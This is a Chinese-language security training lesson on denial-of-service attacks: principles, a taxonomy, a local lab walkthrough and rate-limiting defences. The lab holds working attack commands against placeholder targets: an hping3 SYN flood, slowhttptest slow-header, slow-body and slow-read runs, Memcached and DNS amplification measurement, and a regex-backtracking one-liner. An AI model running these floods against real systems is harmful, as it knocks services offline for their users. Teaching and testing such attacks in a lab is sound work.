拒绝服务攻击
========================================

本节导学
----------------------------------------
学完这一节，你能按"打哪一层"把拒绝服务手法分成四类，能在本地靶场上复现 SYN Flood、应用层 CC 与三种慢速攻击并读出对应指标，能算清一个反射服务的放大倍数，并写出可验证的限速配置。
前置知识：TCP 三次握手与半连接队列（见 ``network/tcp``）、UDP 无连接特性（见 ``network/udp``）、HTTP 连接与超时（见 ``network/http``）。
工作中它出现在：护网期间的流量研判、业务被压垮时的定性、以及给运维写限速与清洗策略。

原理
----------------------------------------
DoS（Denial of Service，拒绝服务）指用各种手段耗尽目标的带宽、连接数、计算或存储资源，使其无法为正常用户提供服务。分布式版本称 DDoS（Distributed Denial of Service），指用足够数量的傀儡主机同时发包，成倍放大威力。
类比：DoS 不是撬锁进屋，而是把店门口堵死。门锁没坏、货也在，但客人进不来，生意就是做不成——所以它攻击的是"可用性"，不是"机密性"。
因果链：任何服务的能力都有上限 → 上限由最紧的那一环决定（带宽、半连接队列、工作进程数、CPU、磁盘 IO）→ 攻击者只需在某一环上持续超量 → 排队与超时开始雪崩 → 正常请求也被拖死。
术语：反射指伪造受害者源地址向第三方发请求、让第三方把响应打给受害者；放大指响应体积除以请求体积，倍数越高越省攻击者带宽；半连接指收到 SYN、回了 SYN+ACK、还没等到 ACK 的连接，占队列不占进程；RTO 是 TCP 重传超时，慢速攻击靠反复触发它拖住连接。

分类与判断
----------------------------------------
按攻击层分四类，每类一句判据：
- 网络层与传输层洪泛：带宽或包转发被打满，判据是出口带宽曲线顶到上限、丢包率飙升
- 协议缺陷型：利用实现漏洞，判据是目标出现异常状态（队列占满、缓冲区溢出、内核补丁版本老旧）
- 反射放大型：判据是目标收到大量"自己没发过请求"的响应包，源端口多为知名 UDP 服务
- 应用层资源型：网络看着正常但进程 CPU 或后端连接被打满，判据是单请求成本远高于攻击成本
按是否分布式分：单源压力测试型与僵尸网络型，判据是源 IP 数量与地理分布；按是否加密分：明文泛洪与 TLS 握手耗尽，判据是握手失败率与证书计算开销。

常见手法
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
- UDP 反射：伪造受害者地址向开放的 UDP 服务发特殊请求报文，数倍于请求的数据被发往受害 IP。常用服务有 NTP、DNS、SSDP、Memcached
- DNS 攻击的细分：DNS Request Flood、DNS Response Flood、虚假源加真实源 DNS Query Flood、权威服务器攻击、Local 服务器攻击
- TCP Flood：伪造源 IP 发送大量 SYN，服务器回 SYN+ACK 后因伪造地址不会回应而停在 SYN_RECV 并重试，最终耗尽等待连接队列
- Shrew DDoS：利用 TCP 重传机制，以固定且恶意挑选的慢速周期反复触发 RTO，把吞吐压到理想速率的一小部分，同时平均速率低到不易被检测；现代操作系统已做修改，多数不受影响
- Ping Of Death：ICMP 报文支持分片重组，发送重组后大于 65536 字节的包导致目标缓冲区溢出；现代系统已做检查
- CC：针对资源的攻击，大量访问搜索页、物品展示页等高消耗功能，或用超大文件上传、大量复杂参数请求拖垮服务
- 慢速攻击：2012 年 OWASP 大会由 Wong Onn Chee 与 Tom Brennan 披露，分 Slow headers、Slow body、Slow read 三种
- 基于服务特性：巨大的 0 字节压缩包、读 ``/dev/urandom`` 这类无上限文件、高频下载大文件、反序列化巨大数组、消耗巨大回溯的正则表达式

常用防护方式
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
- 基于特定攻击的指纹检测攻击，对相应流量做封禁或限速
- 对正常流量建模，对识别出的异常流量做封禁或限速
- 基于 IP 与端口做综合限速策略；基于地理位置做封禁或限速

前置知识速查
----------------------------------------
- 半连接队列：``netstat -an | grep -c SYN_RECV`` 数值持续上涨说明队列在被灌；``ss -lnt`` 的 Send-Q 列是 backlog，Recv-Q 涨到等于它说明已在排队
- 放大倍数：Memcached 的 ``stats items`` 响应可达数十 KB，倍数约五万；DNS 的 ANY 查询约几十倍。限速三件套是 nginx 的 ``limit_req``、``limit_conn`` 与内核的 ``hashlimit``
- 观测角度：``sar -n DEV 1`` 看带宽，``top -H`` 看线程，``ss -s`` 看连接总数

环境准备
----------------------------------------
- 靶场：本机 docker 起一个 nginx 与一个 python 应用，占位 http://TARGET:PORT
- 压测工具：``ab``、``wrk``、``hping3``、``slowhttptest``，只对自有靶场使用
- 观测工具：``ss``、``netstat``、``sar``、``top``，并在应用侧打开访问日志；把 TARGET、PORT、RATE、THREADS 统一在脚本开头赋值，避免手滑打到别的地址

第一步：先测基线，拿到正常水位
----------------------------------------
::

    # 200 并发跑 1 万个请求，记录每秒请求数与响应时间
    ab -n 10000 -c 200 http://TARGET:PORT/
    wrk -t THREADS -c 200 -d 30s --latency http://TARGET:PORT/

应看到：Requests per second 与 Time per request 两行数字，把它记成基线。后面所有"打挂了"的判断都以这两个数为参照，没有基线就无法证明是攻击而不是本身慢。

第二步：复现 SYN Flood 并观察半连接
----------------------------------------
::

    # 一边灌，一边在两个窗口里看
    hping3 -S --flood -p PORT TARGET
    watch -n1 'ss -ant state syn-recv | wc -l; ss -lnt | head'

应看到：syn-recv 计数从个位数跳到数百上千并在数秒内保持高位；新用户的 curl 开始超时。若计数上不去而 CPU 也不高，多半是内核有 SYN Cookie 保护或中间设备在代答。

第三步：应用层 CC 与连接数压满
----------------------------------------
::

    # 选一个真正耗资源的接口，例如带搜索或聚合的页面
    ab -n 20000 -c 500 http://TARGET:PORT/search?q=test
    ss -s | grep -E 'TCP|estab'

应看到：应用进程 CPU 顶满一到两个核，响应时间从毫秒级升到秒级，后端连接池报满。此时带宽可能只用了很小一部分——这就是应用层攻击与流量型攻击最直观的区别。

第四步：三种慢速攻击
----------------------------------------
::

    # Slow headers：慢发头部，占住连接不放手
    slowhttptest -c 1000 -H -g -o slow_h -i 10 -r 200 -t GET -u http://TARGET:PORT/ -x 24 -p 3
    # Slow body：声明很大的 Content-Length，每次只发一点
    slowhttptest -c 500 -B -g -o slow_b -i 110 -r 200 -t POST -u http://TARGET:PORT/ -x 24 -p 3
    # Slow read：以极低速率读取响应
    slowhttptest -c 500 -X -g -o slow_x -r 200 -u http://TARGET:PORT/ -x 24 -p 3

应看到：报告中 pending 连接数持续上升、available 下降；服务端 ``ss -ant state established | wc -l`` 涨到工作进程上限附近。三种模式的区别只在"卡在哪一步"，危害同为耗尽并发名额。

第五步：算清反射放大倍数
----------------------------------------
::

    # 只算账，不对生产环境发包；在自有服务器上量响应体积
    dig +short ANY example.com @DNS_SERVER > resp.txt; wc -c resp.txt

    # Memcached 的放大来自 stats 输出，倍数 = 响应字节 / 请求字节（约 20 字节）
    printf 'stats items\r\n' | nc -u MEMCACHED_HOST 11211 | wc -c

应看到：DNS ANY 响应常在数百到数千字节，对应几十倍放大；Memcached 的 stats 输出可达数十 KB，倍数在数万量级。倍数越高，攻击者用同样的上行带宽能造成越大的下行压力。

第六步：用服务自身特性做资源耗尽
----------------------------------------
::

    # 0 字节压缩包解压炸弹（42.zip 是公开样本，解压后可达 PB 级）
    ls -l 42.zip

    # 正则回溯：一个失败的嵌套量词就能吃满一个核
    python3 -c "import re,time;t=time.time();re.match(r'(a+)+$','a'*28+'!');print(time.time()-t)"

应看到：42.zip 本身只有几十 KB；正则那一行耗时随输入长度指数上升，28 个 a 就到秒级。两者的共同点是"输入很小、消耗很大"；``/dev/urandom`` 这类无上限文件同理，读多少字节就消耗多少。

第七步：加限速再打一遍
----------------------------------------
::

    # nginx：单 IP 每秒 10 个请求、突发 20，并发连接 20
    limit_req_zone $binary_remote_addr zone=perip:10m rate=10r/s;
    limit_conn_zone $binary_remote_addr zone=conn:10m;
    server {
        limit_req zone=perip burst=20 nodelay;
        limit_conn conn 20;
    }

    # 内核侧对新建连接做限速（每 IP 每秒 10 个 SYN）
    nft add rule inet filter input tcp dport PORT meter syn4 '{ip saddr limit rate 10/second}' accept

应看到：重跑第二、四步后，被限速的来源开始收到 503 或直接被丢弃，正常来源的响应时间回到基线附近。只加应用层限速挡不住 SYN Flood，只加内核限速挡不住慢速攻击，两层要同时上。

验证与判读
----------------------------------------
- 成功的判据是"资源曲线与攻击曲线对齐"：攻击开始后某一项指标（带宽、队列、CPU、连接数）单调逼近上限；失败时先查三件事：是否本地回环或中间有清洗设备代答、压测工具是否真的发出去了（``tcpdump -i IFACE port PORT``）、目标是否多副本被负载均衡摊平
- 有 SYN_RECV 但不掉线，多半开着 SYN Cookie，换成应用层手法再测；带宽没满而业务挂了，说明瓶颈在应用层，往连接数与单请求成本方向查

常见坑
----------------------------------------
- 现象：压测没效果。原因：本机压测受自身端口与文件描述符限制，先把 ``ulimit -n`` 调高再测。
- 现象：slowhttptest 报连接被立刻关闭。原因：服务端有最小数据速率或超时配置，本就是有效的防护。
- 现象：SYN Flood 打不动。原因：目标前面有抗 D 设备或云清洗，需按"绕不绕得过"另做判断。
- 现象：加了 limit_req 仍被打挂。原因：限速按 IP 计，攻击来自大量 IP 时单 IP 阈值形同虚设；认为慢速攻击已过时也是错的，现代服务端仍普遍存在长超时配置。

练习
----------------------------------------
1. 在本地靶场上测出 nginx 的基线 RPS，并记录 CPU 到 100% 时的并发数
2. 复现 SYN Flood，截图 syn-recv 计数随时间的变化
3. 分别跑三种 slowhttptest 模式，说明各自卡在协议哪一步
4. 计算 DNS 与 Memcached 的放大倍数，并说明为什么前者更容易被滥用
5. 组合题：目标同时有云 WAF 与源站直连 IP，设计一套"先确认瓶颈层、再选手法、最后验证防护"的流程

小结
----------------------------------------
原理：拒绝服务打的是可用性，攻击哪一层取决于哪一环最先到上限。
判据：带宽满看流量型，带宽不满而 CPU 满看应用层，连接数涨而进程不动看慢速型。
动作：先测基线，再分层复现，最后用两层限速验证防护是否生效。

参考链接
----------------------------------------
- `slowhttptest <https://github.com/shekyan/slowhttptest>`_
- `Slowloris 原理 <https://en.wikipedia.org/wiki/Slowloris_(computer_security)>`_
- `OWASP: Denial of Service <https://owasp.org/www-community/attacks/Denial_of_Service>`_
- `nginx limit_req 模块 <https://nginx.org/en/docs/http/ngx_http_limit_req_module.html>`_
